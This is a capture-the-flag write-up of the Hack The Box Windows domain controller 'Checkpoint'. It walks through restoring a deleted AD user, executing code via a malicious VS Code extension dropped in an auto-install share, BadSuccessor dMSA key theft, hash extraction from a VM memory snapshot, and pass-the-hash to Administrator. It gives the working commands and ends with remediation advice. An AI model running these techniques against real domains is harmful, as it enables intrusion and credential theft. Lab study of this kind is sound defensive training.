---
id: "HTB-2026-CHECKPOINT"
title: "HTB Checkpoint Writeup: BadSuccessor dMSA (Medium Windows)"
seoTitle: "HTB Checkpoint Writeup: BadSuccessor dMSA"
seoDescription: "HTB Checkpoint (checkpoint.htb) writeup, Medium Windows AD: restored user, malicious VS Code extension, BadSuccessor dMSA, then VM memory to Domain Admin."
excerpt: "HTB Checkpoint (checkpoint.htb) writeup, Medium Windows AD: restored user, malicious VS Code extension, BadSuccessor dMSA, then VM memory to Domain Admin."
date: "2026-06-13"
updated: "2026-12-08"
retired: "2026-10-24"
tags: ["WRITEUP", "HACKTHEBOX", "WINDOWS", "MEDIUM", "ACTIVE-DIRECTORY", "BADSUCCESSOR", "DMSA", "VOLATILITY", "PASS-THE-HASH"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "WINDOWS"
difficulty: "MEDIUM"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Route through the machine

Checkpoint is an assumed-breach Active Directory box on Windows Server 2025. The chain recorded in the lab notes is **`alex.turner` → restore the deleted `mark.davies` object → password reuse for write access to the `DevDrop` extension share → code execution as `ryan.brooks` through a malicious VS Code extension → BadSuccessor on a delegated MSA to recover `svc_deploy` → read `VMBackups` → carve the local Administrator hash out of a VMware memory snapshot → pass-the-hash as Administrator**. Each link is an access-control or trust mistake rather than a memory-corruption exploit, which is what makes the box a good tour of modern AD escalation.

`checkpoint.htb` is the domain and `DC01.checkpoint.htb` the only host. `<LAB_IP>` is the address assigned per VPN session. Passwords, NTLM hashes and flags recovered in the lab are replaced with placeholders such as `<PASSWORD>` and `<ADMIN_HASH>`.

## Confirm the surface

A default service scan of the target returns the classic domain-controller fingerprint: DNS (53), Kerberos (88), LDAP and LDAPS (389/636), SMB (445), the global catalog (3268/3269), ADWS (9389) and WinRM (5985).

```bash
nmap -Pn -sC -sV -oA nmap_initial <LAB_IP>
```

The host self-identifies as `DC01` in the `checkpoint.htb` domain, SMB signing is required, and the DC clock runs several hours ahead of the attack host. That skew matters: Kerberos rejects tickets whose timestamps drift too far, so any ticket-based tooling later needs the clock aligned (with `ntpdate`/`faketime`). Map the name before testing anything that depends on hostnames:

```bash
printf '<LAB_IP> dc01.checkpoint.htb checkpoint.htb\n' >> /etc/hosts
```

Checkpoint is an **assumed-breach** scenario, so a low-privileged account is handed to you: `alex.turner` with a known password. Anonymous and guest SMB/LDAP binds expose nothing useful, which is expected on a hardened DC; the supplied credentials are the real starting point.

## Enumerate as `alex.turner` and find the deleted object

Validate the credentials and list shares:

```bash
netexec smb <LAB_IP> -u 'alex.turner' -p '<PASSWORD>' --shares
```

`DevDrop` stands out: its description says it holds approved `.vsix` VS Code extensions (engine `1.118.0`), and Alex has **READ** only. `VMBackups` is visible but denied. The useful next step is to map who can write what, so collect BloodHound data and query writable objects directly:

```bash
bloodyAD -d checkpoint.htb --host dc01.checkpoint.htb -u alex.turner -p '<PASSWORD>' get writable
```

The decisive finding is that `alex.turner` holds **WRITE** over a *deleted* object — `CN=Mark Davies\0ADEL:...,CN=Deleted Objects,DC=checkpoint,DC=htb` — and its container.

### Why a deleted object is still dangerous

When Active Directory deletes an object it does not immediately erase it; it tombstones it (and, with the AD Recycle Bin, keeps most attributes) so it can be recovered within a retention window. During that window the object still has an ACL. If you can write it, you can clear the `isDeleted` flag and restore it. Checkpoint grants Alex exactly that right, so a "deleted" account is really a dormant, attacker-controllable one.

```bash
bloodyAD --host dc01.checkpoint.htb -d checkpoint.htb -u alex.turner -p '<PASSWORD>' \
  set restore 'CN=Mark Davies\0ADEL:...,CN=Deleted Objects,DC=checkpoint,DC=htb'
```

Mark Davies comes back as a live user. Testing the obvious — password reuse — shows that Mark authenticates with the same password Alex uses, and re-listing shares shows the payoff:

```bash
netexec smb <LAB_IP> -u 'mark.davies' -p '<PASSWORD>' --shares   # DevDrop -> READ,WRITE
```

Mark can now drop files into the extension repository.

## Code execution through a malicious VS Code extension

### Why writing to `DevDrop` is code execution

`DevDrop` feeds an automated workflow that installs approved `.vsix` packages into a developer's VS Code. A `.vsix` is just a ZIP with a manifest that declares an *activation event* and a JavaScript entry point. When VS Code loads an extension, it runs that JavaScript in the context of the user whose editor is running — here `ryan.brooks`. Installing packages automatically from a writable share is therefore a supply-chain execution primitive: control the share, control the code that runs in Ryan's session.

A minimal manifest matches the advertised engine and activates immediately:

```json
{
  "name": "demo", "publisher": "checkpoint", "version": "1.0.0",
  "engines": { "vscode": "^1.118.0" },
  "activationEvents": ["*"],
  "main": "./extension.js"
}
```

The `activate` function in `extension.js` is the code that executes as Ryan. For an interactive foothold it launches a reverse shell with Node's `child_process`; the lab notes also used a deliberately narrow variant that only read Ryan's flag and sent it to a listener. Package and upload it:

```bash
npx --yes @vscode/vsce package --no-dependencies -o userflag.vsix
smbclient '//<LAB_IP>/DevDrop' -U 'checkpoint.htb/mark.davies%<PASSWORD>' -c 'put userflag.vsix'
```

After roughly a minute the workflow installs the extension and the payload runs as `checkpoint\ryan.brooks`.

### Why the user flag must be read as Ryan

A detail worth internalising: on Checkpoint the user flag's ACL denies even Administrator and `NT AUTHORITY\SYSTEM`. The notes confirm that a later Administrator shell, and even an `smbexec` SYSTEM context, both get *Access denied* on `C:\Users\ryan.brooks\Desktop\user.txt`. The flag is readable only inside Ryan's own session — which is precisely why the extension path matters and why you cannot shortcut it with the Administrator hash obtained later.

## BadSuccessor: from `ryan.brooks` to `svc_deploy`

From Ryan's context, BloodHound shows he can create objects in `OU=DMSAHolder,DC=checkpoint,DC=htb`.

### Why that is enough

Windows Server 2025 introduced delegated Managed Service Accounts (dMSA) and a migration feature so a dMSA can "succeed" a legacy account. BadSuccessor abuses it: a principal who can create a dMSA in an OU can set the successor/migration attributes so the KDC treats the new dMSA as the heir of a target account, and then hands the dMSA the target's key material. Creating one object becomes a key-theft primitive.

With Ryan's Kerberos ticket exported (Rubeus) and converted to a ccache, the dMSA is created against `svc_deploy`:

```bash
bloodyAD --host dc01.checkpoint.htb -d checkpoint.htb -u ryan.brooks -k ccache=ryan.ccache \
  add badSuccessor evil-dmsa \
  -t 'CN=SVC_DEPLOY,OU=SERVICEACCOUNTS,DC=CHECKPOINT,DC=HTB' \
  --ou 'OU=DMSAHolder,DC=checkpoint,DC=htb'
```

The KDC returns `svc_deploy`'s previous key (its NTLM/RC4). Validate it with pass-the-hash:

```bash
netexec smb <LAB_IP> -u svc_deploy -H <SVC_DEPLOY_HASH>
```

## VMBackups and memory forensics

`svc_deploy` can finally read `VMBackups`, which holds a nightly backup directory with a VMware snapshot. Download only the memory image — the `.vmem` file holds live RAM:

```bash
smbclient '//<LAB_IP>/VMBackups' -U 'checkpoint.htb/svc_deploy%<SVC_DEPLOY_HASH>' --pw-nt-hash \
  -c 'cd "NightlyBackup_2024-11-01/memory forensics"; get "Windows Server 2019-Snapshot1.vmem"'
```

### Why a memory image yields hashes

A running Windows system keeps the `SAM`, `SYSTEM` and `SECURITY` registry hives in memory. LSASS and the registry cache contain the local account password hashes while the machine is live, so a RAM snapshot is effectively a credential dump frozen in time. Volatility reads the hives straight out of the image and reconstructs the hashes:

```bash
vol -q -f 'Windows Server 2019-Snapshot1.vmem' windows.info.Info
vol -q -f 'Windows Server 2019-Snapshot1.vmem' windows.registry.hivelist.HiveList
vol -q -f 'Windows Server 2019-Snapshot1.vmem' windows.hashdump.Hashdump
```

The dump yields the local `Administrator` NT hash (`<ADMIN_HASH>`).

## Domain Administrator and the root flag

### Why the hash is enough

NTLM authentication proves knowledge of the hash, not the plaintext, so a recovered NT hash can be replayed directly ("pass-the-hash"). The snapshot's Administrator hash is accepted by the live DC:

```bash
netexec smb <LAB_IP> -u administrator -H <ADMIN_HASH>
```

From there the root flag is read through remote execution as Administrator (unlike the user flag, root.txt is readable in that context):

```bash
netexec smb <LAB_IP> -u administrator -H <ADMIN_HASH> \
  -x 'powershell -NoProfile -Command "Get-Content C:\Users\max.palmer\Desktop\root.txt"'
```

## Remediation and checks

- Lock down the Deleted Objects container and tombstoned objects: only highly trusted principals should hold WRITE there. Restoring an account must not be a lateral-movement primitive.
- Eliminate password reuse across accounts; the restore only became useful because Mark shared Alex's password.
- Never auto-install packages from a user-writable share. Sign and verify extensions, and run the installer with least privilege so a malicious `.vsix` cannot execute as a developer.
- Treat the right to create a dMSA in an OU as a path to the accounts it can succeed; audit `OU` ACLs on Server 2025 for BadSuccessor and apply the vendor guidance.
- Protect VM memory snapshots like credential stores — restrict the backup share and encrypt snapshots at rest, because a `.vmem` is a live hash dump.

## References

- Lab notes: `rstride/htb` `box/windows/medium/checkpoint/writeup.md`
- [0xdf — HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html) (retirement date 24 Oct 2026)
- [Akamai — BadSuccessor: Abusing dMSA to escalate in Active Directory](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [Volatility 3 documentation](https://volatility3.readthedocs.io/)
